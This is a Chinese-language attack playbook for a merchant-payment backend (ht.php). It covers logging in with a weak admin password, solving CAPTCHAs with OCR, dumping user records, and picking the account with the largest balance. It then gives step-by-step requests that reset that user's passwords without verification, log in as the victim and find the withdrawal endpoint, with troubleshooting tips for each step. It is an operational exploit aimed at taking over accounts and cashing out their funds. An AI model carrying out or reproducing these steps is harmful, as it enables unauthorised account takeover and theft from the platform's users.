# sanf ht.php c=User&a=user_update 任意码户口令重置 → 前台接管 + 提现提交链路

## 原理
admin 会话下 user_update 以正牌表单字段（item_id + password/password2 均为 md5）直接改写目标用户登录/二级密码，无任何旧密码或本人验证 → 任意码商账号接管。接管后用新口令走前台 loginAct 得用户 token，Finance/balance 回显可提余额与提现四要素，提现提交口 balance_cash。

## 前置条件
- sanf admin 弱凭据会话（admin/123456，见姊妹条目 自研码商后台 ht.php admin 弱凭据）
- c=User&a=user_list 抄到目标用户原行全字段（改前备份落盘，必须）
- ddddocr(beta=True) 过 4 位验证码；requests 走 127.0.0.1:7890

## 步骤（requests 示意，字段均 form-urlencoded）
1) admin 登录拿 token
POST /ht.php?c=Login&a=loginAct
acname=admin&pwd=<REDACTED>&code=<ddddocr>
判据 200 {"code":"1","data":{"token":"<T>"}}

2) 抄原行备份
POST /ht.php?c=User&a=user_list  page=1&limit=50&token=<T>
选余额最大目标（本例 uid=1027，可提余额 106573.71，status=2），整行 JSON 落盘。

3) 口令重置（表单字段来自 User_user 页 JS；password/password2 JS 端 md5）
POST /ht.php?c=User&a=user_update
item_id=1027&gid=<原gid>&status=2&account=<PHONE>&paccount=&realname=<原>&nickname=<原>&phone=<PHONE>&password=<REDACTED>&password2=<REDACTED>&is_google=0&token=<T>
判据 200 {"code":"1","msg":"操作成功"}

4) 被接管账号前台登录
POST /ht.php?c=Login&a=loginAct
acname=<PHONE>&pwd=<REDACTED>&code=<ddddocr>
判据 {"code":"1","msg":"登录成功","data":{"token":"<用户token>"}}

5) 余额与提现要素回显
POST /ht.php?c=Finance&a=balance  token=<用户token>
回显：可提余额 / 接单余额 / 冻结 / 单笔上下限 / 日累计 / 手续费公式 / 提现提交口
本例：可提 ¥106573.71、接单 0.01、单笔 100–50000、日累计 10000000、手续费=金额×0+3、
提现口 c=Finance&a=balance_cash(blog_id, money, password2=md5)

## 失败常见原因
- user_update 少带原行必填字段（gid/status/realname/nickname 等）→ 静默或报错；对照 User_user 页 JS 按字段名全量提交
- password/password2 忘 md5 → 登录不成功
- is_google=1 的目标需额外动态码，优先选 is_google=0
- 验证码识别错 → 重取 varify_code 重试
- 目标 status 非 2（正常）→ 登录被拒

## 注意
改口令前必须 user_list 抄全原行落盘，便于事后还原（原 password 为 md5 值，备份 JSON 里直接可得）。